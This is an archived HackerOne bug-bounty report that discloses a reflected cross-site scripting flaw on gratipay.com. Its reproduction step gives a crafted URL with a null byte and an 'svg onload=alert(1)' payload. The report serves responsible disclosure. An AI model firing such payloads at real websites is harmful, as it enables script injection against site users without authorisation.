---
title: "Reflected XSS - gratipay.com"
type: raw-vuln-report
source: hackerone
program: gratipay
platform_id: "262852"
url: https://hackerone.com/reports/262852
severity: medium
state: closed
published: 2017-08-24
submitted: 2017-08-24
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS - gratipay.com

## Report Details
- **Report ID**: 262852
- **URL**: https://hackerone.com/reports/262852
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2017-08-24T06:46:14.853Z
- **Disclosed**: 2017-08-24T23:01:51.105Z

## Reporter
- **Username**: tungpun
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: gratipay

## Vulnerability Information
# Summary

I would like to report a Reflected XSS on gratipay.com.

# Browsers Verified In

  * Firefox 55.0.2 (up to date)

# Steps To Reproduce

  Goto this URL:
`https://gratipay.com/on/npm/cx%00A<svg onload=alert(1)>`

{F215426}

## Attachments
- Screen_Shot_2017-08-24_at_2.44.20_PM.png
